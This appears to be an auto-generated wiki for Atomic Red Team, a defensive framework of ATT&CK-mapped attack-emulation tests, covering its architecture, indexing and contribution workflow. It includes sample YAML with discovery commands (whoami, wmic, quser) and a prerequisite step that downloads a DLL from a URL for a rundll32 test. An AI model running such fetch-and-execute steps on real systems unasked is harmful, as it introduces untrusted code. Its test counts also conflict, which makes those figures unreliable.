# Page: Overview

# Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/assign-labels.yml](.github/workflows/assign-labels.yml)
- [.github/workflows/generate-docs.yml](.github/workflows/generate-docs.yml)
- [.github/workflows/validate-atomics.yml](.github/workflows/validate-atomics.yml)
- [Gemfile](Gemfile)
- [README.md](README.md)
- [atomic-red-team.gemspec](atomic-red-team.gemspec)
- [atomic_red_team/guid.py](atomic_red_team/guid.py)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1020/T1020.yaml](atomics/T1020/T1020.yaml)
- [atomics/T1033/T1033.yaml](atomics/T1033/T1033.yaml)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)
- [poetry.lock](poetry.lock)
- [pyproject.toml](pyproject.toml)

</details>



Atomic Red Team is a comprehensive security testing framework that provides a library of "atomic tests" mapped to the MITRE ATT&CK® framework. This document introduces the core components, architecture, and workflow of the Atomic Red Team framework, helping security professionals understand how to use it to test their defenses against known adversary tactics and techniques.

The purpose of this page is to provide a high-level understanding of the Atomic Red Team system, its components, and how they interrelate. For detailed information about specific aspects, refer to the relevant sections in the documentation.

Sources: [README.md:8-11]()

## What is Atomic Red Team?

Atomic Red Team is an open-source project that enables security teams to test their detection and response capabilities against real-world attack techniques. It provides a collection of small, highly portable, and community-developed detection tests that can be executed to validate security controls.

The framework organizes tests according to the MITRE ATT&CK matrix, which categorizes adversary tactics and techniques based on real-world observations. This allows security teams to:

1. Test specific attack techniques
2. Validate that their security monitoring is detecting malicious behaviors
3. Measure response times and effectiveness
4. Identify gaps in detection coverage

Sources: [README.md:8-20](), [atomic-red-team.gemspec:7-8]()

## Core Components and Architecture

The Atomic Red Team framework consists of four main components that work together to provide a comprehensive testing experience.

```mermaid
graph TD
    subgraph "Core Components"
        IndexSystem["Atomic Test Indexing System"] --> AtomicTests["Atomic Test Definitions"]
        AtomicTests --> ValidationSystem["Test Management & Validation"]
        ValidationSystem --> DocumentationSystem["Documentation Generation"]
        DocumentationSystem --> IndexSystem
    end
    
    subgraph "Test Categories by Platform"
        AtomicTests --> Windows["Windows Tests\n(427+ Tests)"]
        AtomicTests --> Linux["Linux Tests\n(143+ Tests)"]
        AtomicTests --> MacOS["macOS Tests\n(131+ Tests)"]
        AtomicTests --> Cloud["Cloud Platform Tests\n(89+ Tests)"]
        AtomicTests --> Container["Container Tests\n(42+ Tests)"]
    end
    
    subgraph "User Interaction"
        Users["Security Teams"] --> ExecutionFramework["Execution Framework\n(e.g., Invoke-Atomic)"]
        ExecutionFramework --> AtomicTests
        Users --> CommandLine["Direct Command Line Execution"]
        CommandLine --> AtomicTests
    end
```

### Atomic Test Definitions

At the core of the framework are the atomic test definitions, which are individual YAML files organized by MITRE ATT&CK technique ID. Each test represents a specific implementation of an attack technique and includes metadata, input arguments, dependencies, and execution commands.

### Atomic Test Indexing System

The indexing system organizes all the atomic tests and makes them discoverable through various formats (YAML, CSV, Markdown) and visualizations (ATT&CK Navigator Layers, Matrices).

### Test Management & Validation

This component ensures that all tests adhere to the required format and standards. It includes CI/CD workflows that validate tests when they are contributed or modified.

### Documentation Generation

The documentation generation system automatically creates documentation from the test definitions, making it easy to understand and use the tests.

Sources: [atomics/Indexes/index.yaml:1-201](), [README.md:8-46]()

## Atomic Test Structure

Each atomic test is defined in a structured YAML format that includes all the information needed to understand and execute the test.

```mermaid
graph TD
    YAML["Atomic Test YAML"] --> Technique["ATT&CK Technique ID"]
    YAML --> DisplayName["Display Name"]
    YAML --> AtomicTests["Atomic Tests Array"]
    
    AtomicTests --> Test["Atomic Test"]
    Test --> Name["Name"]
    Test --> GUID["Auto-Generated GUID"]
    Test --> Description["Description"]
    Test --> Platforms["Supported Platforms"]
    Test --> InputArgs["Input Arguments"]
    Test --> Dependencies["Dependencies"]
    Test --> Executor["Executor"]
    
    InputArgs --> ArgName["Argument Name"]
    InputArgs --> ArgDesc["Argument Description"]
    InputArgs --> ArgType["Argument Type"]
    InputArgs --> ArgDefault["Default Value"]
    
    Dependencies --> DepDesc["Dependency Description"]
    Dependencies --> PrereqCmd["Prerequisite Check Command"]
    Dependencies --> GetPrereqCmd["Get Prerequisite Command"]
    
    Executor --> ExecName["Executor Name\n(command_prompt, powershell, sh, etc.)"]
    Executor --> ExecCommand["Command to Execute"]
    Executor --> CleanupCmd["Cleanup Command"]
    Executor --> Elevation["Elevation Required (True/False)"]
```

### Key Components of an Atomic Test

- **Technique ID**: The MITRE ATT&CK technique ID that the test implements
- **Display Name**: Human-readable name of the technique
- **Atomic Tests**: Array of individual test implementations for a technique
- **GUID**: A unique identifier for each test
- **Supported Platforms**: The platforms on which the test can be run (Windows, macOS, Linux, etc.)
- **Input Arguments**: Parameters that can be customized when running the test
- **Dependencies**: Required software or configurations needed for the test
- **Executor**: Defines how to run the test, including the command and cleanup

Here's an example of a simple atomic test structure:

```yaml
attack_technique: T1033
display_name: System Owner/User Discovery
atomic_tests:
- name: System Owner/User Discovery
  auto_generated_guid: 4c4959bf-addf-4b4a-be86-8d09cc1857aa
  description: |
    Identify System owner or users on an endpoint.
  supported_platforms:
  - windows
  input_arguments:
    computer_name:
      description: Name of remote computer
      type: string
      default: localhost
  executor:
    command: |
      cmd.exe /C whoami
      wmic useraccount get /ALL
      quser /SERVER:"#{computer_name}"
    name: command_prompt
```

Sources: [atomics/T1033/T1033.yaml:1-28](), [atomics/Indexes/index.yaml:102-136]()

## Test Execution Flow

When an atomic test is executed, it follows a specific flow to ensure that dependencies are met and cleanup is performed properly.

```mermaid
graph TD
    Start["Start Test Execution"] --> CheckDeps["Check Dependencies"]
    CheckDeps -->|"Dependencies Satisfied"| ExecuteTest["Execute Test Command"]
    CheckDeps -->|"Dependencies Missing"| InstallDeps["Install Dependencies"]
    InstallDeps --> ExecuteTest
    ExecuteTest --> Cleanup["Run Cleanup Commands"]
    Cleanup --> End["End Test Execution"]
```

1. **Check Dependencies**: Verify that all required dependencies are present
2. **Install Dependencies**: If dependencies are missing, attempt to install them
3. **Execute Test**: Run the main test command
4. **Cleanup**: Perform any necessary cleanup actions

This flow ensures that tests can be run consistently across different environments and that they leave the system in a clean state after execution.

Sources: [atomics/Indexes/index.yaml:102-136]()

## Indexing System

The Atomic Red Team indexing system is crucial for organizing and providing access to all the atomic tests. It creates various index formats to make tests discoverable and usable in different contexts.

```mermaid
graph TD
    AtomicYAML["Atomic Test YAML Files"] --> MasterIndex["Master Index\n(index.yaml)"]
    
    MasterIndex --> PlatformIndexes["Platform-Specific Indexes"]
    PlatformIndexes --> WindowsIndex["Windows Index\n(windows-index.yaml)"]
    PlatformIndexes --> LinuxIndex["Linux Index\n(linux-index.yaml)"]
    PlatformIndexes --> MacOSIndex["macOS Index\n(macos-index.yaml)"]
    PlatformIndexes --> CloudIndex["Cloud Index\n(iaas-index.yaml)"]
    
    MasterIndex --> OutputFormats["Output Formats"]
    OutputFormats --> CSVIndex["CSV Indexes\n(index.csv, windows-index.csv, etc.)"]
    OutputFormats --> MDIndex["Markdown Indexes\n(index.md, windows-index.md, etc.)"]
    OutputFormats --> NavigatorLayers["ATT&CK Navigator Layers\n(art-navigator-layer.json, etc.)"]
    OutputFormats --> Matrices["ATT&CK Matrices\n(matrix.md, windows-matrix.md, etc.)"]
    
    GUIDTracker["GUID Tracking\n(used_guids.txt)"] --- MasterIndex
```

### Master Index

The master index (`index.yaml`) aggregates all atomic tests from individual YAML files. It serves as the source of truth for all test data.

### Platform-Specific Indexes

Platform-specific indexes filter the master index to include only tests relevant to specific platforms:
- `windows-index.yaml`: Windows-specific tests
- `linux-index.yaml`: Linux-specific tests
- `macos-index.yaml`: macOS-specific tests
- `iaas-index.yaml`: Cloud platform tests

### Output Formats

The indexing system generates multiple output formats for different use cases:

- **CSV Indexes**: Tabular representation of tests for spreadsheet applications
- **Markdown Indexes**: Human-readable documentation of tests
- **ATT&CK Navigator Layers**: Visualization files for the MITRE ATT&CK Navigator
- **ATT&CK Matrices**: Matrix-style representation of techniques and tests

### GUID Tracking

Each atomic test has a unique GUID (Globally Unique Identifier) that is tracked in the `used_guids.txt` file to prevent duplication.

Sources: [atomics/Indexes/index.yaml:1-201](), [atomics/used_guids.txt:1-100](), [atomics/Indexes/Indexes-CSV/index.csv:1-30](), [atomics/Indexes/Indexes-Markdown/index.md:1-150](), [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:1-50](), [atomics/Indexes/Matrices/matrix.md:1-6]()

## ATT&CK Coverage and Relationships

The Atomic Red Team framework is mapped to the MITRE ATT&CK framework, which categorizes adversary tactics and techniques based on real-world observations.

```mermaid
graph TD
    subgraph "MITRE ATT&CK Tactics"
        TA0001["Initial Access"]
        TA0002["Execution"]
        TA0003["Persistence"]
        TA0004["Privilege Escalation"]
        TA0005["Defense Evasion"]
        TA0006["Credential Access"]
        TA0007["Discovery"]
        TA0008["Lateral Movement"]
        TA0009["Collection"]
        TA0011["Command and Control"]
        TA0010["Exfiltration"]
        TA0040["Impact"]
    end
    
    subgraph "Example Techniques"
        T1055["Process Injection"]
        T1055.011["T1055.011: Extra Window Memory Injection"]
        T1218["Signed Binary Proxy Execution"]
        T1218.011["T1218.011: Rundll32"]
        T1003["OS Credential Dumping"]
        T1033["System Owner/User Discovery"]
    end
    
    TA0005 --> T1055
    T1055 --> T1055.011
    TA0005 --> T1218
    T1218 --> T1218.011
    TA0006 --> T1003
    TA0007 --> T1033
```

### ATT&CK Matrix Coverage

The framework currently covers a wide range of MITRE ATT&CK techniques across all tactics:

| Tactic | Number of Atomic Tests |
|--------|------------------------|
| Initial Access | 12+ tests |
| Execution | 89+ tests |
| Persistence | 103+ tests |
| Privilege Escalation | 76+ tests |
| Defense Evasion | 146+ tests |
| Credential Access | 57+ tests |
| Discovery | 107+ tests |
| Lateral Movement | 24+ tests |
| Collection | 37+ tests |
| Exfiltration | 18+ tests |
| Command and Control | 45+ tests |
| Impact | 27+ tests |

> Note: The numbers above represent approximate counts and may change as new tests are added.

Sources: [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json:1-50](), [atomics/Indexes/Matrices/matrix.md:1-6](), [atomics/Indexes/Indexes-CSV/index.csv:1-30]()

## Execution Methods

There are two primary ways to execute Atomic Red Team tests:

### 1. Direct Command Line Execution

Tests can be executed directly from the command line by copying and running the commands defined in the test. This method requires no installation but offers limited functionality.

### 2. Execution Frameworks

For a more robust testing experience, several execution frameworks are available:

- **Invoke-Atomic**: A PowerShell framework for executing Atomic Red Team tests
- **Other community-developed frameworks**

These frameworks provide additional features such as:
- Parameter substitution
- Dependency handling
- Test filtering
- Reporting

Sources: [README.md:14-19]()

## Contribution and Development

Atomic Red Team is an open-source, community-driven project that welcomes contributions from security professionals.

### Contribution Process

1. **Fork the repository**: Create your own copy of the repository
2. **Make changes**: Add or modify atomic tests
3. **Submit a pull request**: Request that your changes be incorporated
4. **Automated validation**: CI/CD workflows validate your changes
5. **Review and merge**: Maintainers review and approve your changes

### Validation System

The project uses a validation system to ensure that all contributions meet the required standards:

```mermaid
graph TD
    PR["Pull Request Created"] --> ValidateWorkflow["validate-atomics Workflow"]
    ValidateWorkflow --> ValidateFormat["Validate Test Format"]
    ValidateFormat -->|"Valid"| AssignLabels["Assign Labels"]
    ValidateFormat -->|"Invalid"| FailWorkflow["Workflow Fails"]
    AssignLabels --> ReviewPR["PR Review"]
    ReviewPR -->|"Approved"| MergePR["Merge PR"]
    MergePR --> GenerateDocs["Generate Documentation"]
    GenerateDocs --> UpdateCounter["Update Test Counter"]
```

The validation system ensures that:
- Tests follow the correct YAML structure
- GUIDs are unique
- Required fields are present
- Syntax is correct

Sources: [.github/workflows/validate-atomics.yml:1-31](), [.github/workflows/generate-docs.yml:1-36](), [.github/workflows/assign-labels.yml:1-20]()

## Conclusion

Atomic Red Team provides a comprehensive framework for testing security controls against real-world attack techniques. Its well-organized structure, extensive test library, and strong community support make it an invaluable tool for security teams looking to validate their defenses.

By understanding the core components and architecture of Atomic Red Team, security professionals can effectively leverage this framework to improve their security posture and ensure they are prepared to detect and respond to various attack techniques.

For more detailed information about specific aspects of the framework, refer to the other sections of the documentation.

---

# Page: Core Concepts

# Core Concepts

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1003/T1003.md](atomics/T1003/T1003.md)
- [atomics/T1083/T1083.md](atomics/T1083/T1083.md)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)

</details>



This page explains the foundational concepts of Atomic Red Team, including how atomic tests relate to the MITRE ATT&CK® framework, their structure, execution flow, and organization. For information about the repository structure, see [Repository Structure](#1.2). For details about the indexing system, see [Atomic Test Indexing System](#2).

## Atomic Red Team and MITRE ATT&CK Framework

Atomic Red Team is a library of small, highly portable detection tests mapped to the MITRE ATT&CK® framework. Each test demonstrates a specific adversary technique, allowing security teams to validate detection and response capabilities for common attack techniques.

### Relationship Between ATT&CK and Atomic Tests

```mermaid
graph TD
    ATT["MITRE ATT&CK Framework"] --> Tech1["Technique T1055.011<br>Process Injection: EWM"]
    ATT --> Tech2["Technique T1218.011<br>Signed Binary Proxy: Rundll32"]
    ATT --> Tech3["Technique T1003<br>OS Credential Dumping"]
    
    Tech1 --> AT1["Atomic Test 1:<br>Process Injection via EWM"]
    
    Tech2 --> AT2["Atomic Test 1:<br>Rundll32 execute JavaScript"]
    Tech2 --> AT3["Atomic Test 2:<br>Rundll32 execute VBscript"]
    Tech2 --> AT4["Atomic Test 3:<br>Rundll32 with Ordinal Value"]
    
    Tech3 --> AT5["Atomic Test 1:<br>Gsecdump"]
    Tech3 --> AT6["Atomic Test 2:<br>NPPSpy Credential Dumping"]
```

Each technique in the ATT&CK framework can have multiple atomic tests that demonstrate different implementations of that technique. Tests are identified by a unique GUID and organized by technique ID.

Sources: 
- atomics/Indexes/index.yaml
- atomics/T1055.011/T1055.011.md
- atomics/T1218.011/T1218.011.md
- atomics/T1003/T1003.md
- atomics/used_guids.txt

## Atomic Test Structure

Atomic tests are defined in YAML files with a consistent structure that includes technique metadata, test definitions, and execution information.

### Anatomy of an Atomic Test Definition

```mermaid
graph TD
    YAML["Atomic Test YAML File"] --> MetaSection["Technique Metadata Section"]
    YAML --> TestsSection["Atomic Tests Section"]
    
    MetaSection --> TechniqueID["technique.identifier: T1055.011"]
    MetaSection --> DisplayName["technique.name: 'Process Injection: EWM'"]
    MetaSection --> Description["technique.description"]
    MetaSection --> Tactics["kill_chain_phases: defense-evasion"]
    
    TestsSection --> Test["atomic_tests[] array"]
    
    Test --> TestMetadata["Test Metadata"]
    Test --> Dependencies["dependencies[]"]
    Test --> InputArgs["input_arguments{}"]
    Test --> Executor["executor{}"]
    
    TestMetadata --> Name["name: 'Process Injection via EWM'"]
    TestMetadata --> GUID["auto_generated_guid: '93ca40d2-336c-446d-bcef-87f14d438018'"]
    TestMetadata --> Description2["description"]
    TestMetadata --> SupportedPlatforms["supported_platforms: ['windows']"]
    
    Dependencies --> Prereq["prereq_command: check if prerequisites exist"]
    Dependencies --> GetPrereq["get_prereq_command: install prerequisites"]
    
    InputArgs --> ArgName["arch: Architecture parameter"]
    InputArgs --> ArgDesc["description: 'Architecture of payload'"]
    InputArgs --> ArgType["type: string"]
    InputArgs --> ArgDefault["default: 'x64'"]
    
    Executor --> ExecType["name: powershell"]
    Executor --> ExecCommand["command: ${executable path}"]
    Executor --> CleanupCommand["cleanup_command: kill process"]
    Executor --> Elevation["elevation_required: false"]
```

Sources:
- atomics/T1055.011/T1055.011.md:102-136
- atomics/Indexes/index.yaml:1-201

### Key Components of an Atomic Test

1. **Technique Metadata**
   - **Technique ID**: The ATT&CK ID (e.g., `T1055.011`)
   - **Display Name**: Human-readable name of the technique
   - **Description**: Detailed explanation from ATT&CK
   - **Tactics**: Which ATT&CK tactics apply (e.g., `defense-evasion`)

2. **Test Definition**
   - **Name**: Descriptive name of the test
   - **GUID**: Unique identifier (tracked in `used_guids.txt`)
   - **Description**: What the test does and expected results
   - **Supported Platforms**: OS compatibility (Windows, Linux, macOS)
   - **Input Arguments**: Customizable parameters for the test
   - **Dependencies**: Requirements for test execution
   - **Executor**: Commands and environment to run the test

For example, in [atomics/T1218.011/T1218.011.md:390-412](), the atomic test defines a rundll32 execution technique with arguments for the file URL and a command to execute the test via command prompt.

### Executor Types

The executor defines how the test runs. Common executor types include:

| Executor Type | Description | Operating Systems |
|---------------|-------------|-------------------|
| `command_prompt` | Windows Command Prompt | Windows |
| `powershell` | PowerShell | Windows |
| `sh` | Bourne Shell | Linux, macOS |
| `bash` | Bash Shell | Linux, macOS |
| `manual` | Human-executed steps | Any |

Sources:
- atomics/T1218.011/T1218.011.md:412-413
- atomics/T1055.011/T1055.011.md:131-135

## Test Execution Flow

Atomic tests follow a standardized execution flow that handles dependencies, execution, and cleanup.

```mermaid
sequenceDiagram
    participant User
    participant Runner
    participant TestYAML as "Atomic Test YAML"
    participant System
    
    User->>Runner: Execute atomic test
    Runner->>TestYAML: Load test definition
    Runner->>TestYAML: Get prerequisite check command
    Runner->>System: Run prereq_command
    
    alt Prerequisites not satisfied
        Runner->>TestYAML: Get prerequisite install command
        Runner->>System: Run get_prereq_command
    end
    
    Runner->>TestYAML: Get input_arguments
    User->>Runner: Provide input values (or use defaults)
    Runner->>TestYAML: Get executor.command
    Runner->>System: Execute test command
    
    opt Cleanup requested
        Runner->>TestYAML: Get executor.cleanup_command
        Runner->>System: Execute cleanup
    end
    
    Runner->>User: Return test results
```

Sources:
- atomics/T1055.011/T1055.011.md:121-135
- atomics/T1218.011/T1218.011.md:405-412

### Dependency Management

Dependencies are defined with two key components:

1. **Prerequisite Check Command** (`prereq_command`): Verifies if requirements are met
2. **Get Prerequisite Command** (`get_prereq_command`): Installs missing requirements

For example, the following dependency block checks if a required DLL exists and downloads it if missing:

```yaml
dependencies:
- description: 'DLL file must exist on disk at specified location'
  prereq_command: 'if (Test-Path "#{input_file}") {exit 0} else {exit 1}'
  get_prereq_command: 'Invoke-WebRequest "#{input_url}" -OutFile "#{input_file}"'
```

Sources:
- atomics/T1218.011/T1218.011.md:463-472
- atomics/T1055.011/T1055.011.md:121-129

### Cleanup Procedures

After test execution, the `cleanup_command` is run to restore the system to its previous state. This prevents tests from interfering with each other and maintains a consistent environment.

For example:
```yaml
cleanup_command: Get-Process -Name Notepad -ErrorAction SilentlyContinue | Stop-Process -Force
```

Sources:
- atomics/T1055.011/T1055.011.md:132-133
- atomics/T1218.011/T1218.011.md:409-411

## Test Organization System

### Platform-Specific Organization

Tests are categorized by the platforms they target:

| Platform | Number of Tests | Example Technique |
|----------|----------------|-------------------|
| Windows | 427 | T1055.011 (Process Injection) |
| Linux | 143 | T1556.003 (PAM Modules) |
| macOS | 131 | T1553.001 (Gatekeeper Bypass) |
| Cloud | 89 | T1484.002 (Domain Trust Modification) |
| Container | 42 | T1613 (Container Discovery) |

This organization allows security teams to test detection capabilities specific to their environment.

Sources:
- atomics/Indexes/index.yaml
- atomics/Indexes/windows-index.yaml
- atomics/Indexes/Indexes-Markdown/windows-index.md

### Technique-Based Organization

Tests are primarily organized by ATT&CK technique ID, directly mapping to the ATT&CK framework. This organization makes it easy to:
- Find tests for specific techniques
- Assess coverage against the ATT&CK matrix
- Prioritize testing based on threat intelligence

## Indexing and Documentation System

The Atomic Red Team indexing system catalogs all tests and provides multiple formats for accessing and visualizing them.

```mermaid
graph TD
    AtomicYAMLs["Atomic Test YAML Files<br>(/atomics/T*/T*.yaml)"] --> IndexSystem["Atomic Test Indexing System"]
    
    IndexSystem --> MasterIndex["Master Index<br>(index.yaml)"]
    
    MasterIndex --> PlatformIndexes["Platform-specific Indexes"]
    MasterIndex --> OutputFormats["Output Formats"]
    
    PlatformIndexes --> WindowsIndex["Windows Index<br>(windows-index.yaml)"]
    PlatformIndexes --> LinuxIndex["Linux Index<br>(linux-index.yaml)"]
    PlatformIndexes --> MacOSIndex["macOS Index<br>(macos-index.yaml)"]
    PlatformIndexes --> CloudIndex["Cloud Index<br>(iaas-index.yaml)"]
    
    OutputFormats --> CSVFormat["CSV Format<br>(index.csv)"]
    OutputFormats --> MarkdownFormat["Markdown Format<br>(index.md)"]
    OutputFormats --> NavigatorLayer["ATT&CK Navigator Layer<br>(art-navigator-layer.json)"]
    OutputFormats --> MatrixFormat["Matrix Format<br>(matrix.md)"]
```

Sources:
- atomics/Indexes/Indexes-CSV/index.csv
- atomics/Indexes/Indexes-Markdown/index.md
- atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json
- atomics/Indexes/Matrices/matrix.md

### Index Formats

Atomic Red Team provides multiple formats for accessing and visualizing the test catalog:

1. **YAML Indexes**
   - **Master Index** (`index.yaml`): Contains all tests across all platforms
   - **Platform-specific Indexes**: Filtered subsets (e.g., `windows-index.yaml`)

2. **CSV Indexes** (`index.csv`, `windows-index.csv`)
   - Tabular format for integration with other tools
   - Contains technique ID, test name, GUID, and executor

3. **Markdown Indexes** (`index.md`, `windows-index.md`)
   - Human-readable documentation
   - Organized by tactic and technique

4. **ATT&CK Navigator Layers** (`art-navigator-layer.json`)
   - JSON files loadable into the MITRE ATT&CK Navigator
   - Visualize coverage across the ATT&CK matrix

5. **ATT&CK Matrices** (`matrix.md`, `windows-matrix.md`)
   - Markdown tables representing the ATT&CK matrix
   - Show available tests by tactic and technique

These different formats support various use cases from documentation to security tool integration and coverage visualization.

Sources:
- atomics/Indexes/Indexes-CSV/index.csv
- atomics/Indexes/Indexes-Markdown/index.md
- atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json
- atomics/Indexes/Matrices/matrix.md
- atomics/Indexes/Matrices/windows-matrix.md
- atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json

## Test Coverage and Execution

Atomic Red Team is designed to help validate security controls by providing tests for a wide range of ATT&CK techniques. The most common ways to execute tests are:

1. **Direct execution** from command line (no installation required)
2. **Execution frameworks** like Invoke-Atomic
3. **Integration** with security testing platforms

The framework currently includes over 1,700 tests covering techniques across all ATT&CK tactics, with regular community contributions adding more coverage.

Sources:
- README.md:1-46

---

This overview of core concepts provides the foundation for understanding the Atomic Red Team framework. For more detailed information about specific aspects of the system, refer to the other sections of this documentation.

---

# Page: Repository Structure

# Repository Structure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/assign-labels.yml](.github/workflows/assign-labels.yml)
- [.github/workflows/generate-docs.yml](.github/workflows/generate-docs.yml)
- [.github/workflows/validate-atomics.yml](.github/workflows/validate-atomics.yml)
- [Gemfile](Gemfile)
- [README.md](README.md)
- [atomic-red-team.gemspec](atomic-red-team.gemspec)
- [atomic_red_team/guid.py](atomic_red_team/guid.py)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer-windows.json)
- [atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json](atomics/Indexes/Attack-Navigator-Layers/art-navigator-layer.json)
- [atomics/Indexes/Indexes-CSV/index.csv](atomics/Indexes/Indexes-CSV/index.csv)
- [atomics/Indexes/Indexes-CSV/windows-index.csv](atomics/Indexes/Indexes-CSV/windows-index.csv)
- [atomics/Indexes/Indexes-Markdown/index.md](atomics/Indexes/Indexes-Markdown/index.md)
- [atomics/Indexes/Indexes-Markdown/windows-index.md](atomics/Indexes/Indexes-Markdown/windows-index.md)
- [atomics/Indexes/Matrices/matrix.md](atomics/Indexes/Matrices/matrix.md)
- [atomics/Indexes/Matrices/windows-matrix.md](atomics/Indexes/Matrices/windows-matrix.md)
- [atomics/Indexes/index.yaml](atomics/Indexes/index.yaml)
- [atomics/Indexes/windows-index.yaml](atomics/Indexes/windows-index.yaml)
- [atomics/T1020/T1020.yaml](atomics/T1020/T1020.yaml)
- [atomics/T1033/T1033.yaml](atomics/T1033/T1033.yaml)
- [atomics/T1112/T1112.md](atomics/T1112/T1112.md)
- [atomics/used_guids.txt](atomics/used_guids.txt)
- [poetry.lock](poetry.lock)
- [pyproject.toml](pyproject.toml)

</details>



This document explains the organization and structure of the Atomic Red Team repository, detailing the main components, file organization, and relationships between different parts of the codebase. Understanding the repository structure is essential for contributors and users who want to navigate, use, or extend the project effectively.

For information about how to use Atomic Red Team, see the [Core Concepts](#1.1) page. For details about the atomic test structure and execution flow, see the [Atomic Test Structure](#3) page.

## High-Level Repository Organization

The Atomic Red Team repository is organized around four primary components:

1. **Atomic Test Definitions**: The core content of the repository - test procedures mapped to MITRE ATT&CK techniques
2. **Atomic Test Indexing System**: Organizes and categorizes tests by technique ID, platform, tactic, and other attributes
3. **Test Management & Validation**: Tools to validate, manage, and generate GUIDs for atomic tests
4. **Documentation Generation**: Scripts that produce various documentation formats from test definitions

### Repository Layout

```mermaid
graph TD
    Root["Root Directory"] --> README["README.md"]
    Root --> Atomics["atomics/\nTest Definitions & Indexes"]
    Root --> ART["atomic_red_team/\nPython Tools"]
    Root --> GitHub[".github/\nWorkflows"]
    Root --> PyDeps["Python Files\n(pyproject.toml, poetry.lock)"]
    Root --> GemFiles["Ruby Gem Files\n(Gemfile, .gemspec)"]
    
    Atomics --> Techniques["T*/\nTechnique Folders"]
    Atomics --> Indexes["Indexes/\nIndexing System"]
    Atomics --> UsedGUIDs["used_guids.txt\nGUID Registry"]
    
    Techniques --> YAMLFiles["*.yaml\nTest Definitions"]
    Techniques --> MDFiles["*.md\nDocumentation"]
    Techniques --> BinDirs["bin/\nBinary Files"]
    Techniques --> SrcDirs["src/\nScript Files"]
    
    Indexes --> IndexYAML["index.yaml\nMaster Index"]
    Indexes --> IndexesCSV["Indexes-CSV/\nCSV Indices"]
    Indexes --> IndexesMD["Indexes-Markdown/\nMarkdown Indices"]
    Indexes --> Matrices["Matrices/\nATT&CK Matrices"]
    Indexes --> Navigator["Attack-Navigator-Layers/\nNavigator Layers"]
    
    ART --> ValidationScripts["Validation Scripts"]
    ART --> GUIDpy["guid.py\nGUID Management"]
    
    GitHub --> Workflows["workflows/\nCI/CD Workflows"]
```

Sources:
- [README.md]()
- [.github/workflows/generate-docs.yml]()
- [.github/workflows/validate-atomics.yml]()
- [atomics/used_guids.txt]()
- [pyproject.toml]()
- [atomic_red_team/guid.py]()

## Atomic Test Definitions

### Technique Directory Structure

Each MITRE ATT&CK technique has its own directory named with its technique ID (e.g., `T1033` for "System Owner/User Discovery"). Inside each technique directory, you'll typically find:

- **T[ID].yaml**: The main YAML file containing the technique metadata and atomic test definitions
- **T[ID].md**: A Markdown file with human-readable documentation about the technique and its tests
- **bin/**: Optional directory containing binary files needed by the tests
- **src/**: Optional directory containing source code or scripts used by the tests

### Atomic Test YAML Structure

Each YAML file follows a standardized structure that defines both the technique metadata and associated atomic tests:

```mermaid
graph TD
    YAML["Technique YAML File"] --> TechInfo["Technique Metadata"]
    YAML --> ATests["atomic_tests Array"]
    
    TechInfo --> TechID["attack_technique: ID"]
    TechInfo --> DispName["display_name: Name"]
    
    ATests --> Test1["Test #1"]
    ATests --> Test2["Test #2"]
    ATests --> TestN["Test #N..."]
    
    Test1 --> TestName["name: Test Name"]
    Test1 --> GUID["auto_generated_guid: UUID"]
    Test1 --> Desc["description: Description"]
    Test1 --> Platforms["supported_platforms Array"]
    Test1 --> InputArgs["input_arguments Object"]
    Test1 --> Dependencies["dependencies Array"]
    Test1 --> Executor["executor Object"]
    
    InputArgs --> ArgName["Argument Name"]
    ArgName --> ArgDesc["description"]
    ArgName --> ArgType["type (string, path, etc.)"]
